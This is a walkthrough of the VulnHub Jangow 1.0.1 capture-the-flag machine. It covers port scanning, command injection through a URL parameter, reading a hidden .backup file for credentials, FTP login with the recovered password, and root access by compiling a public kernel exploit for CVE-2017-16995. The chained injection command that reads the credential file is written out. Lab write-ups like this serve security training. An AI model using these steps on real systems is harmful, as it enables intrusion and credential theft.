# JANGOW-1.0.1-Walkthrough-Vulnhub

This is a walkthrough for the Jangow machine from VulnHub. It covers the entire exploitation process, including enumeration, LFI, credential discovery, privilege escalation, and finally rooting the machine.

# 1. Setup

* Import the .ova file into VirtualBox.
* Run the machine.
<img width="493" height="182" alt="VirtualBox_jangow 01_02_12_2026_06_47_3" src="https://github.com/user-attachments/assets/db10e834-659a-43ed-81b8-b9caf5074964" />

Target IP is 192.168.43.176

# 2. Port scanning with Nmap
    nmap -sV -sC 192.168.43.176
  <img width="800" height="329" alt="kali-linux-2026 1-vmware-amd64-2026-12-02-07-09-07" src="https://github.com/user-attachments/assets/3836d8a5-1fc1-470f-85f7-cf4b5dba1de3" />

Open Ports : 
  * 21 (FTP)
  * 80 (HTTP)

# 3. Web Enumeration
    Visiting http://192.168.43.176 reveals a website with a "Buscar" tab.
<img width="1160" height="529" alt="kali-linux-2026 1-vmware-amd64-2026-12-02-07-25-19" src="https://github.com/user-attachments/assets/f801c4cc-e025-4cf7-9bef-a35b74a0132d" />
<img width="1160" height="381" alt="kali-linux-2026 1-vmware-amd64-2026-12-02-07-26-51" src="https://github.com/user-attachments/assets/29685436-066d-4694-9840-b242413530c8" />

On the blank page, there is nothing catchy.. however, when you look closely, something very interesting is in the URL that could facilitate what is called a Local File Inclusion(LFI) attack.

Local File Inclusion is an attack technique in which attackers trick a web application into either running or exposing files on a web server. LFI attacks can expose sensitive information, and in severe cases, they can lead to cross-site scripting (XSS)and remote code execution

I tested a simple command injection payload (id) in this URL and it brought back positive results as shown below in photo.
<img width="1160" height="342" alt="kali-linux-2026 1-vmware-amd64-2026-12-02-07-43-06" src="https://github.com/user-attachments/assets/4e3e5e5c-fa41-46cb-8a67-00a3b5e37364" />

# 4. Credential Discovery
    Exploring the web root:
        pwd
        ls -all /var/www/html
<img width="1164" height="471" alt="kali-linux-2026 1-vmware-amd64-2026-12-02-13-07-14" src="https://github.com/user-attachments/assets/3b9953c1-2d57-4f22-a12d-5a5de1b0f88f" />

Found a hidden file: .backup

    Let's see what we can find in there with this command: ls -all;cd ..;ls -all;cat .backup
    Contents of .backup reveal MySQL credentials. .backup has read and write permissions. 
    Also, since FTP port is open, let's test those credentials on the FTP service.
<img width="1164" height="537" alt="kali-linux-2026 1-vmware-amd64-2026-12-02-13-20-16" src="https://github.com/user-attachments/assets/2d9d56da-5e75-4c25-9170-19194b9e17bf" />

I switched my network mid-session so the IP of the lab machine changed to 192.168.0.5

You should be fine on your end tho.. thanks ;

# 5. FTP Access & File Upload
Login to FTP using:

    ftp 192.168.0.5
Credentials:
    
    Username: jangow01
    Password: abygurl69
<img width="711" height="396" alt="kali-linux-2026 1-vmware-amd64-2026-12-02-13-44-53" src="https://github.com/user-attachments/assets/d8bfc9e1-bf54-45bb-b08f-779349f32cdf" />

Now that we are logged in, lets capture our flags and gain root access.

<img width="800" height="266" alt="kali-linux-2026 1-vmware-amd64-2026-12-02-13-55-37" src="https://github.com/user-attachments/assets/a96502b2-2d05-4546-a63d-6b728cf3b34c" />

    get user.txt
Go to kali working directory and cat user.txt

<img width="533" height="126" alt="kali-linux-2026 1-vmware-amd64-2026-12-02-14-05-58" src="https://github.com/user-attachments/assets/8e8252d1-4dcc-4718-b2b2-82a7cd6685eb" />

    First flag captured.

Now let's gain root access.

# 6. Privilege Escalation

In our lab machine let's login with the same credentials as the ftp

<img width="800" height="600" alt="VirtualBox_jangow 01_02_12_2026_14_12_11" src="https://github.com/user-attachments/assets/9aa68701-0c0e-4a00-8fe1-2bb111918b36" />

    Check the kernel version: uname -a
 <img width="800" height="600" alt="VirtualBox_jangow 01_02_12_2026_14_19_00" src="https://github.com/user-attachments/assets/52ec5429-bf54-4557-b09f-d964288c6c27" />

Based on this version of linux, we need to download an exploit (CVE-2017-16995) that will help to exploit local privilege escalation by starting a reverse connection. Here's the link to the exploit https://www.exploit-db.com/exploits/45010

Downloaded and saved it as jangow.c

Upload it via FTP:

    put jangow.c
<img width="1164" height="583" alt="kali-linux-2026 1-vmware-amd64-2026-12-02-15-35-40" src="https://github.com/user-attachments/assets/0800fd64-9554-4ae1-945b-59f3ec4c6a90" />

# 7. Compilation & Exploitation
    
On the Jangow machine; let's compile and assemble the .c file using the gcc command: 

gcc jangow.c -o jangow Now to make it executable: chmod +x jangow Then execute the script: ./jangow

    gcc jangow.c -o 
    chmod +x jangow
    ./jangow
<img width="800" height="600" alt="VirtualBox_jangow 01_02_12_2026_15_52_46" src="https://github.com/user-attachments/assets/24251f01-f0b9-43b4-9f64-20bf6cacf44f" />

We are root!

    ls /root
    cat /root/proof.txt
Grab the root flag
<img width="800" height="600" alt="VirtualBox_jangow 01_02_12_2026_15_57_03" src="https://github.com/user-attachments/assets/c0b50e08-94ed-46bf-a389-ac0841f7269b" />

Privilege escalation achieved!
